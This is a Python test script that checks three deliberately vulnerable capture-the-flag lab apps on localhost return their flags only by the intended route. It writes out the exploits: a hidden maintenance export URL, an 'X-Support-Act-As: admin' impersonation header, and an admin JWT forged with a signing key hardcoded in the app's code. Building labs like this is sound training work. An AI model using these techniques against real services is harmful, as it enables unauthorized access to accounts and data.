#!/usr/bin/env python3
"""Proves each white-box lab app answers its flag on the intended path only.

    python3 tests/verify_lab.py            # against the 127.0.0.1 ports of docker-compose.yml

Stdlib only. Exits non-zero on the first broken check.
"""
import base64
import hashlib
import hmac
import json
import os
import sys
import time
import urllib.error
import urllib.request

HIDDEN = f"http://127.0.0.1:{os.environ.get('WB_HIDDEN_PORT', '9301')}"
HEADER = f"http://127.0.0.1:{os.environ.get('WB_HEADER_PORT', '9302')}"
TOKEN = f"http://127.0.0.1:{os.environ.get('WB_TOKEN_PORT', '9303')}"


def call(method, url, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(url, data=data, method=method,
                                 headers={"Content-Type": "application/json", **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()


def check(name, ok):
    print(("PASS " if ok else "FAIL ") + name)
    if not ok:
        sys.exit(1)


def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def main():
    s, body = call("GET", f"{HIDDEN}/")
    check("WB1 home links no maintenance route", s == 200 and "maint" not in body)
    check("WB1 route without confirm is 404", call("GET", f"{HIDDEN}/ops/v2/maint-9c41/export")[0] == 404)
    s, body = call("GET", f"{HIDDEN}/ops/v2/maint-9c41/export?confirm=yes-export")
    check("WB1 confirmed export holds the flag", s == 200 and "WBFLAG{" in body)

    s, body = call("POST", f"{HEADER}/api/login", {"username": "guest", "password": "guest"})
    tok = json.loads(body)["token"]
    s, body = call("GET", f"{HEADER}/api/notes", headers={"Authorization": f"Bearer {tok}"})
    check("WB2 guest notes hold no flag", s == 200 and "WBFLAG{" not in body)
    s, body = call("GET", f"{HEADER}/api/notes", headers={"Authorization": f"Bearer {tok}", "X-Support-Act-As": "admin"})
    check("WB2 support header reads the admin note", s == 200 and "WBFLAG{" in body)

    s, body = call("POST", f"{TOKEN}/api/login", {"username": "guest", "password": "guest"})
    tok = json.loads(body)["token"]
    check("WB3 guest token is refused on admin", call("GET", f"{TOKEN}/api/admin/invoices", headers={"Authorization": f"Bearer {tok}"})[0] == 403)
    key = "bl-7Qm2vX9r-k4Lz8Pq1-Tw6Ns3Hy"
    head = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    claims = b64(json.dumps({"sub": "guest", "role": "admin", "exp": int(time.time()) + 600}).encode())
    mac = b64(hmac.new(key.encode(), f"{head}.{claims}".encode(), hashlib.sha256).digest())
    s, body = call("GET", f"{TOKEN}/api/admin/invoices", headers={"Authorization": f"Bearer {head}.{claims}.{mac}"})
    check("WB3 a token signed with the code's key reads the admin invoice", s == 200 and "WBFLAG{" in body)
    print("all checks passed")


if __name__ == "__main__":
    main()
